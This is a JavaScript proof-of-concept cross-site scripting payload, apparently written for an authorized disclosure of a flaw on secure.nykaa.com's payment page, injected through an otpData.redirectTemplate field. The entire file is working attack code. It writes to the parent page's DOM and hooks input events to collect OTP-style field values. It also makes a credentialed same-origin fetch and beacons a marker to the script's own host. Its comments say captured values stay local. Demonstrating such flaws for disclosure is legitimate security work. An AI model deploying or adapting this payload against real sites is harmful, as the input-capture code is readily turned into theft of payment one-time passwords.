// Harmless canary payload for the authorized Nykaa Finding #2 proof.
// Executes inside an unsandboxed about:srcdoc iframe injected through
// otpData.redirectTemplate, with same-origin access to the parent payment page.
// PUBLIC-SAFE: never transmits captured input; it only displays values locally.
(function () {
  var script = document.currentScript;
  var origin = script && script.src ? new URL(script.src).origin : location.origin;
  var marker = 'ARTEX_XSS_' + Date.now();

  // Proof that attacker-controlled JavaScript is running with access to the
  // genuine secure.nykaa.com parent DOM.
  parent.document.documentElement.setAttribute('data-artex-xss', marker);

  var banner = parent.document.createElement('div');
  banner.id = 'artex-banner';
  banner.setAttribute(
    'style',
    'position:fixed;top:0;left:0;right:0;z-index:99999;background:#b00020;color:#fff;' +
    'padding:8px;font:14px monospace;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.4)'
  );
  banner.textContent = 'Authorized PoC - attacker JavaScript executed on secure.nykaa.com';
  parent.document.body.appendChild(banner);

  // Local-only canary input capture: display in the injected yellow panel.
  // No fetch/beacon carries the typed value anywhere.
  var cap = parent.document.getElementById('artex-captured');
  var onlyOtpStyleInputs = function (input) {
    var ml = input.getAttribute('maxlength');
    var im = (input.getAttribute('inputmode') || '').toLowerCase();
    var type = (input.getAttribute('type') || 'text').toLowerCase();
    return ml === '1' || im === 'numeric' || type === 'tel' || type === 'number';
  };
  parent.document.addEventListener('input', function () {
    var inputs = Array.prototype.slice.call(parent.document.querySelectorAll('input'));
    var picked = inputs.filter(onlyOtpStyleInputs);
    var all = (picked.length ? picked : inputs)
      .map(function (i) { return i.value || ''; })
      .join('');
    if (cap) {
      cap.textContent = 'Captured canary input: ' + all + ' (local display only - not transmitted)';
    }
  }, true);

  // Same-origin request proof: status and size only, no response body stored.
  var so = parent.document.getElementById('artex-sameorigin');
  fetch('/manifest.json', { credentials: 'include' })
    .then(function (r) {
      return r.text().then(function (t) {
        if (so) {
          so.textContent = 'Same-origin /manifest.json: HTTP ' + r.status + ' (' + t.length + ' bytes)';
        }
      });
    })
    .catch(function (e) {
      if (so) so.textContent = 'Same-origin read error: ' + e.name;
    });

  // Harmless execution marker; contains only a timestamp, never user input.
  try {
    fetch(origin + '/x.js?exec=' + encodeURIComponent(marker), {
      mode: 'no-cors',
      cache: 'no-store'
    });
  } catch (e) {}
})();
